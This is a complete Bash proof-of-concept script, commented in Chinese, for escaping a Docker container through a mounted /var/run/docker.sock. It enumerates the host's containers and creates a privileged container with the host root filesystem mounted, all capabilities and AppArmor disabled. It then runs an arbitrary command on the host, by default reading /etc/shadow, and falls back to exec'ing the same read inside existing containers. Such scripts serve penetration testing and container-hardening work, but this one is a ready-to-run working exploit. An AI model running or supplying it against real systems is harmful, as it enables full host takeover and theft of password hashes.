#!/bin/bash
# =============================================================================
# PoC: Docker Socket 逃逸 - 通过挂载的 Docker Socket 控制宿主机
# 场景: 容器内存在 /var/run/docker.sock 时，可操纵宿主机 Docker daemon
# 风险等级: 严重 (Critical)
# =============================================================================
# 用法: ./docker-socket.sh [宿主机命令]

set -euo pipefail

# ==================== 配置 ====================
DOCKER_SOCKET="/var/run/docker.sock"
HOST_CMD="${1:-cat /etc/shadow}"  # 默认读取 /etc/shadow 作为证明
ESCAPE_IMAGE="alpine:latest"     # 用于逃逸的镜像
CONTAINER_NAME="escape_$(head -c 6 /dev/urandom | xxd -p 2>/dev/null || echo 'poc123')"
CLEANUP_DONE=0

# ==================== 颜色输出 ====================
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

log_info()  { echo -e "${CYAN}[*]${NC} $1"; }
log_ok()    { echo -e "${GREEN}[+]${NC} $1"; }
log_warn()  { echo -e "${YELLOW}[!]${NC} $1"; }
log_error() { echo -e "${RED}[-]${NC} $1"; }

# ==================== 清理函数 ====================
cleanup() {
    if [[ "$CLEANUP_DONE" -eq 1 ]]; then return; fi
    CLEANUP_DONE=1
    log_info "清理逃逸容器: $CONTAINER_NAME"

    # 通过 Docker API 删除逃逸容器
    if [[ -S "$DOCKER_SOCKET" ]]; then
        curl -s --unix-socket "$DOCKER_SOCKET" \
            -X DELETE "http://localhost/v1.24/containers/$CONTAINER_NAME?force=true" \
            2>/dev/null || true
        log_info "已删除逃逸容器"
    fi
}

trap cleanup EXIT INT TERM

# ==================== API 请求封装 ====================
docker_api() {
    local method="$1"
    local endpoint="$2"
    local data="${3:-}"

    if [[ -n "$data" ]]; then
        curl -s --unix-socket "$DOCKER_SOCKET" \
            -H "Content-Type: application/json" \
            -X "$method" \
            -d "$data" \
            "http://localhost/v1.24$endpoint" 2>/dev/null
    else
        curl -s --unix-socket "$DOCKER_SOCKET" \
            -H "Content-Type: application/json" \
            -X "$method" \
            "http://localhost/v1.24$endpoint" 2>/dev/null
    fi
}

# ==================== 检查 Docker Socket ====================
check_docker_socket() {
    log_info "检查 Docker Socket 可访问性..."

    if [[ ! -S "$DOCKER_SOCKET" ]]; then
        log_error "Docker Socket 不存在: $DOCKER_SOCKET"

        # 检查其他可能的位置
        for alt_sock in /var/run/docker.sock /run/docker.sock /var/run/docker.sock.1; do
            if [[ -S "$alt_sock" ]]; then
                log_warn "发现替代 Socket: $alt_sock"
                DOCKER_SOCKET="$alt_sock"
                break
            fi
        done

        if [[ ! -S "$DOCKER_SOCKET" ]]; then
            log_error "未找到可用的 Docker Socket"
            exit 1
        fi
    fi

    # 检查读写权限
    if [[ ! -r "$DOCKER_SOCKET" ]] || [[ ! -w "$DOCKER_SOCKET" ]]; then
        log_error "Docker Socket 权限不足"
        exit 1
    fi

    log_ok "Docker Socket 可访问: $DOCKER_SOCKET"
}

# ==================== 枚举容器信息 ====================
enumerate_containers() {
    log_info "枚举所有容器..."

    local containers
    containers=$(docker_api GET "/containers/json?all=true")

    if [[ -z "$containers" ]] || [[ "$containers" == "null" ]]; then
        log_error "无法获取容器列表"
        return 1
    fi

    echo ""
    echo "=== 宿主机容器列表 ==="
    echo "$containers" | python3 -c "
import sys, json
try:
    data = json.load(sys.stdin)
    for c in data:
        name = c.get('Names', ['unknown'])[0]
        image = c.get('Image', 'unknown')
        state = c.get('State', 'unknown')
        print(f'  名称: {name:30s} 镜像: {image:20s} 状态: {state}')
except Exception as e:
    print(f'  解析失败: {e}')
" 2>/dev/null || echo "$containers"
    echo "========================"
    echo ""
}

# ==================== 获取 Docker 版本信息 ====================
get_docker_info() {
    log_info "获取 Docker daemon 信息..."

    local info
    info=$(docker_api GET "/version")

    if [[ -n "$info" ]]; then
        local version
        version=$(echo "$info" | python3 -c "import sys,json; print(json.load(sys.stdin).get('Version','unknown'))" 2>/dev/null || echo "unknown")
        log_ok "Docker 版本: $version"
    fi

    # 获取宿主机信息
    local system_info
    system_info=$(docker_api GET "/info")
    if [[ -n "$system_info" ]]; then
        local os_type kernel_version
        os_type=$(echo "$system_info" | python3 -c "import sys,json; print(json.load(sys.stdin).get('OperatingSystem','unknown'))" 2>/dev/null || echo "unknown")
        kernel_version=$(echo "$system_info" | python3 -c "import sys,json; print(json.load(sys.stdin).get('KernelVersion','unknown'))" 2>/dev/null || echo "unknown")
        log_ok "宿主机 OS: $os_type"
        log_ok "宿主机内核: $kernel_version"
    fi
}

# ==================== 创建特权容器实现逃逸 ====================
create_escaped_container() {
    log_info "创建特权容器实现逃逸..."

    # 容器配置: 特权模式 + 挂载宿主机根目录
    local container_config
    read -r -d '' container_config <<'EOCONFIG' || true
{
    "Image": "IMAGE_PLACEHOLDER",
    "Cmd": ["sh", "-c", "CMD_PLACEHOLDER"],
    "Binds": ["/:/host:rw"],
    "Privileged": true,
    "NetworkMode": "host",
    "PidMode": "host",
    "CapAdd": ["ALL"],
    "SecurityOpt": ["apparmor=unconfined"],
    "Labels": {"escape": "poc"}
}
EOCONFIG

    # 替换占位符
    container_config=$(echo "$container_config" | sed "s|IMAGE_PLACEHOLDER|$ESCAPE_IMAGE|g")

    # 对命令进行 JSON 转义
    local escaped_cmd
    escaped_cmd=$(echo "$HOST_CMD" | python3 -c "import sys,json; print(json.dumps(sys.stdin.read().strip()))" 2>/dev/null || echo "\"$HOST_CMD\"")
    container_config=$(echo "$container_config" | sed "s|CMD_PLACEHOLDER|$escaped_cmd|")

    log_info "正在拉取镜像: $ESCAPE_IMAGE"
    # 尝试拉取镜像（可能失败，如果本地已有则忽略）
    docker_api POST "/images/create?fromImage=$ESCAPE_IMAGE" '{}' >/dev/null 2>&1 || true

    # 创建容器
    log_info "创建容器: $CONTAINER_NAME"
    local create_response
    create_response=$(docker_api POST "/containers/create?name=$CONTAINER_NAME" "$container_config")

    local container_id
    container_id=$(echo "$create_response" | python3 -c "import sys,json; print(json.load(sys.stdin).get('Id',''))" 2>/dev/null || echo "")

    if [[ -z "$container_id" ]]; then
        log_error "创建容器失败"
        log_error "响应: $create_response"
        return 1
    fi

    log_ok "容器已创建: $container_id"

    # 启动容器
    log_info "启动容器..."
    local start_response
    start_response=$(docker_api POST "/containers/$CONTAINER_NAME/start" "")
    local start_status=$?

    if [[ "$start_status" -ne 0 ]]; then
        log_error "启动容器失败"
        return 1
    fi

    # 等待容器执行完毕
    sleep 2

    # 获取容器输出
    log_info "获取逃逸命令输出..."
    echo ""
    echo "=== 宿主机命令输出 ($HOST_CMD) ==="
    docker_api GET "/containers/$CONTAINER_NAME/logs?stdout=true&stderr=true" | \
        strings | grep -v '^$' | head -n 30
    echo "=================================="
    echo ""

    log_ok "逃逸成功! 已通过 Docker Socket 在宿主机执行命令"
}

# ==================== 替代方法: 使用现有容器 ====================
alternative_escape() {
    log_info "尝试替代逃逸方法: 使用现有特权容器..."

    # 查找已存在的特权容器
    local containers
    containers=$(docker_api GET "/containers/json?all=true")

    if [[ -z "$containers" ]]; then
        log_error "无法获取容器列表"
        return 1
    fi

    # 尝试在现有容器中执行命令
    local container_ids
    container_ids=$(echo "$containers" | python3 -c "
import sys, json
data = json.load(sys.stdin)
for c in data[:3]:  # 只取前3个
    cid = c.get('Id', '')[:12]
    print(cid)
" 2>/dev/null)

    for cid in $container_ids; do
        log_info "尝试在容器 $cid 中执行命令..."
        local exec_config='{"Cmd":["sh","-c","cat /host/etc/shadow 2>/dev/null || echo NOT_MOUNTED"],"AttachStdout":true,"AttachStderr":true}'

        local exec_id
        exec_id=$(docker_api POST "/containers/$cid/exec" "$exec_config" | \
            python3 -c "import sys,json; print(json.load(sys.stdin).get('Id',''))" 2>/dev/null)

        if [[ -n "$exec_id" ]]; then
            log_ok "在容器 $cid 创建 exec: $exec_id"
            docker_api POST "/exec/$exec_id/start" '{"Detach":false,"Tty":false}' 2>/dev/null | strings || true
        fi
    done
}

# ==================== 主逻辑 ====================
main() {
    echo "============================================="
    echo " Docker Socket 逃逸 PoC"
    echo "============================================="
    echo ""

    # 步骤1: 检查 Docker Socket
    check_docker_socket

    # 步骤2: 获取 Docker 信息
    get_docker_info

    # 步骤3: 枚举容器
    enumerate_containers

    # 步骤4: 创建特权容器逃逸
    create_escaped_container || {
        log_warn "创建新容器失败，尝试替代方法..."
        alternative_escape
    }

    echo ""
    log_ok "PoC 执行完毕"
    log_info "清理操作将在脚本退出时自动执行"
}

main "$@"
